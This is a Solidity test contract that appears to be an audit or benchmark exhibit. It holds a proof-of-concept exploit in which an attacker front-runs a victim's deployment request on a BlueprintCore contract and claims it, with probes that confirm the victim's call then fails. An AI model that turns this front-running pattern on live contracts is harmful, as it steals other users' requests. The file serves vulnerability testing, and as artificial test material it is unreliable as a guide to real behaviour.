// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, proposal, url);
        vm.prank(victim);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, proposal, url);

        // Probe 1: victim legitimately picks up req1 — must succeed
        vm.prank(victim);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "probe1 failed");

        // Attack: attacker front-runs via private relay and claims req2
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe 2: victim tries to pick up req2 — must now revert
        vm.prank(victim);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "probe2 should fail");
    }
}
